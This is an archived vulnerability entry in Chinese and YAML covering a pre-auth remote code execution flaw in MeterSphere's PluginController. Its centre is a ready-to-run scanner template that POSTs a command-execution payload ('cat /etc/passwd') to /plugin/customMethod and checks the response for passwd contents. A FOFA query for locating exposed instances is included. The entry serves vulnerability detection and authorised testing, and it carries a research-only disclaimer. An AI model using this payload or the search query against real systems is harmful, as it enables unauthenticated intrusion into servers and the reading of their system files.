---
title: 'metersphere-plugincontroller-rce: MeterSphere PluginController Pre-auth RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: MeterSphere PluginController
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/metersphere-plugincontroller-rce.yaml
biupoc_url: https://poc.biu.life/ti/OoKqBR42RQiq6VXdQ3P2QGNXd6O-aFsDmn5y3IK-mcp7qaxIJMaKWQlSMBCeVK-6-amsDZnORaRVAN_RXrJhh9GGmxwI32WTKOOCSbrxn3Gwv1E
references:
- https://y4er.com/posts/metersphere-plugincontroller-pre-auth-rce/
- https://www.cnblogs.com/Hi-blog/p/metersphere-rce.html
- https://idocdown.com/app/articles/blogs/detail/15299
- https://github.com/emadshanab/goby-poc6/blob/master/MeterSphere-Remote-Code-Execution.json
- https://github.com/metersphere/metersphere/issues/8653
- https://jiwo.org/ken/detail.php?id=3375
---

# metersphere-plugincontroller-rce: MeterSphere PluginController Pre-auth RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OoKqBR42RQiq6VXdQ3P2QGNXd6O-aFsDmn5y3IK-mcp7qaxIJMaKWQlSMBCeVK-6-amsDZnORaRVAN_RXrJhh9GGmxwI32WTKOOCSbrxn3Gwv1E) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MeterSphere PluginController
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: body="Metersphere"

## PoC

```yaml
id: metersphere-plugincontroller-rce

info:
  name: MeterSphere PluginController Pre-auth RCE
  author: xpoc
  severity: critical
  verified: true
  description: |-
    fofa: body="Metersphere"
  reference:
    - https://xz.aliyun.com/t/10772
  tags: metersphere,rce
  created: 2023/06/22

rules:
  r0:
    request:
      method: POST
      path: /plugin/customMethod
      headers:
        Content-Type: application/json
      body: '{"entry": "Evil", "request": "cat /etc/passwd"}'
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_metersphere-plugincontroller-rce-metersphere-plugincontroller-pre-auth-rce.yaml`](../../pocs/2025/2025_metersphere-plugincontroller-rce-metersphere-plugincontroller-pre-auth-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/metersphere-plugincontroller-rce.yaml
- https://y4er.com/posts/metersphere-plugincontroller-pre-auth-rce/
- https://www.cnblogs.com/Hi-blog/p/metersphere-rce.html
- https://idocdown.com/app/articles/blogs/detail/15299
- https://github.com/emadshanab/goby-poc6/blob/master/MeterSphere-Remote-Code-Execution.json
- https://github.com/metersphere/metersphere/issues/8653
- https://jiwo.org/ken/detail.php?id=3375
